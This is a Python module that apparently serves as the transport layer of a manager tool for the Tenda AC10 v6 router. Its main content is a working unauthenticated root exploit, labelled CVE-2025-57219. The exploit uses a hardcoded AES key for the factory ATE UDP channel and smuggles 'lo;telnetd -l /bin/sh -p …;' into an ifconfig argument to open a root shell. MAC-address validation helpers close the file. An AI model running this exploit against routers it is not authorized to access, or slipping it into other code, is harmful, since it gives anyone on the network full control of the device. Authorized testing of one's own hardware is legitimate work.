#!/usr/bin/env python3
"""
tenda_ate — low-level ATE/root-shell transport for the Tenda AC10 v6.

This module contains only the pieces the root-driven manager needs:

* AES-128-CBC helpers for the stock ATE UDP channel (pycryptodome when
  available, otherwise the ``openssl`` CLI),
* ``RootShell`` (telnet IAC stripping) and ``AteClient`` (the unauthenticated
  ``/goform/ate`` bootstrap),
* pure MAC helpers shared by the CLI and the feature validators.

No scan, gateway, speed or network-specific defaults live here.
Authorized testing only.
"""

from __future__ import annotations

import re
import socket
import subprocess
import time

ATE_KEY = b"Tenda0123456789M"
ATE_IV = b"\x00" * 16
ATE_PORT = 7329
USER_AGENT = "tenda-ate"

try:
    from Crypto.Cipher import AES as _AES

    def _cbc(data, decrypt):
        cipher = _AES.new(ATE_KEY, _AES.MODE_CBC, ATE_IV)
        return cipher.decrypt(data) if decrypt else cipher.encrypt(data)

except Exception:

    def _cbc(data, decrypt):
        cmd = [
            "openssl",
            "enc",
            "-aes-128-cbc",
            "-K",
            ATE_KEY.hex(),
            "-iv",
            ATE_IV.hex(),
            "-nopad",
        ]
        if decrypt:
            cmd.append("-d")
        return subprocess.run(cmd, input=data, capture_output=True, check=True).stdout


def _enc(plaintext):
    """Pad with NULs to a 16-byte boundary and encrypt (ATE wire format)."""
    if len(plaintext) % 16:
        plaintext += b"\x00" * (16 - len(plaintext) % 16)
    return _cbc(plaintext, False)


def _dec(ciphertext):
    """Decrypt a multiple of 16 bytes; empty input yields empty output."""
    ciphertext = ciphertext[: len(ciphertext) // 16 * 16]
    return _cbc(ciphertext, True) if ciphertext else b""


class RootShell:
    """Interactive root shell on the router, with telnet IAC stripping."""

    def __init__(self, host, port, timeout=6.0):
        self.sock = socket.create_connection((host, port), timeout=timeout)
        self.sock.settimeout(1.0)

    @staticmethod
    def _strip(data):
        out = bytearray()
        i = 0
        while i < len(data):
            if data[i] == 255 and i + 1 < len(data):
                cmd = data[i + 1]
                if cmd == 255:
                    out.append(0xFF)
                elif cmd in (251, 252, 253, 254):
                    i += 3
                    continue
                elif cmd == 250:
                    j = data.find(b"\xff\xf0", i)
                    i = (j + 2) if j != -1 else len(data)
                    continue
                i += 2
                continue
            out.append(data[i])
            i += 1
        return out.decode("utf-8", "replace")

    def _read(self, seconds):
        buf = b""
        end = time.time() + seconds
        while time.time() < end:
            try:
                chunk = self.sock.recv(8192)
                if not chunk:
                    break
                buf += chunk
            except socket.timeout:
                continue
        return self._strip(buf)

    def run(self, command, wait=1.6):
        self._read(0.6)
        self.sock.sendall(command.encode() + b"\n")
        return self._read(wait)

    def close(self):
        try:
            self.sock.sendall(b"exit\n")
        except OSError:
            pass
        self.sock.close()


class AteClient:
    """Unauthenticated root RCE on Tenda AC10 v6 (CVE-2025-57219)."""

    def __init__(self, host, shell_port=2323, verbose=False):
        self.host = host
        self.shell_port = shell_port
        self.verbose = verbose

    def start(self, timeout=6.0):
        req = (
            f"GET /goform/ate HTTP/1.0\r\nHost: {self.host}\r\n"
            f"User-Agent: {USER_AGENT}\r\nConnection: close\r\n\r\n"
        ).encode()
        sock = socket.create_connection((self.host, 80), timeout=timeout)
        try:
            sock.sendall(req)
            sock.settimeout(timeout)
            data = b""
            while True:
                try:
                    chunk = sock.recv(4096)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
        finally:
            sock.close()
        body = data.split(b"\r\n\r\n", 1)[-1].decode("latin-1", "replace")
        if "mfg" not in body.lower():
            raise RuntimeError(f"/goform/ate unexpected: {body[:120]!r}")
        return body.strip()

    def _exec(self, argument, timeout=4.0):
        plaintext = ("ifconfig " + argument).encode() + b"\x00"
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(timeout)
        try:
            sock.sendto(_enc(plaintext), (self.host, ATE_PORT))
            data, _ = sock.recvfrom(4096)
            return _dec(data)
        finally:
            sock.close()

    def shell(self):
        self._exec(f"lo;telnetd -l /bin/sh -p {self.shell_port};")
        time.sleep(0.8)
        return RootShell(self.host, self.shell_port)

    def kill_shells(self):
        try:
            self._exec("lo;killall telnetd 2>/dev/null;")
        except Exception:
            pass

    def run(self, command, wait=1.6):
        shell = self.shell()
        try:
            return shell.run(command, wait=wait)
        finally:
            shell.close()
            self.kill_shells()


# ------------------------------------------------------------------ MAC helpers
MAC_RE = re.compile(r"^(?:[0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$")


def valid_mac(value):
    """True for six colon-separated hex octets, with no surrounding space."""
    return bool(MAC_RE.match(value or ""))


def mac_subtract(mac, amount):
    """Subtract *amount* from a 48-bit MAC with wraparound."""
    parts = [int(part, 16) for part in mac.split(":")]
    value = 0
    for part in parts:
        value = (value << 8) | part
    value = (value - amount) & ((1 << 48) - 1)
    return ":".join(
        f"{(value >> shift) & 0xFF:02x}" for shift in (40, 32, 24, 16, 8, 0)
    )


def sta_mac_error(mac):
    """Return a human-readable error for a user-supplied WISP STA MAC, or None.

    The firmware derives the station address as ``wlan1_mac + 3``, so values
    below ``00:00:00:00:00:03`` would underflow. Multicast, all-zero and
    broadcast addresses are also rejected; the regular ``valid_mac`` check
    keeps the input shell-safe.
    """
    if not valid_mac(mac):
        return "invalid MAC address (expected aa:bb:cc:dd:ee:ff)"
    value = int(mac.replace(":", ""), 16)
    if value == 0:
        return "MAC must not be all zero"
    if value == (1 << 48) - 1:
        return "MAC must not be broadcast (ff:ff:ff:ff:ff:ff)"
    if int(mac.split(":")[0], 16) & 0x01:
        return "MAC must be unicast (first octet must not be multicast)"
    if value < 3:
        return "MAC is too low: wlan1_mac would underflow (STA must be >= 00:00:00:00:00:03)"
    return None
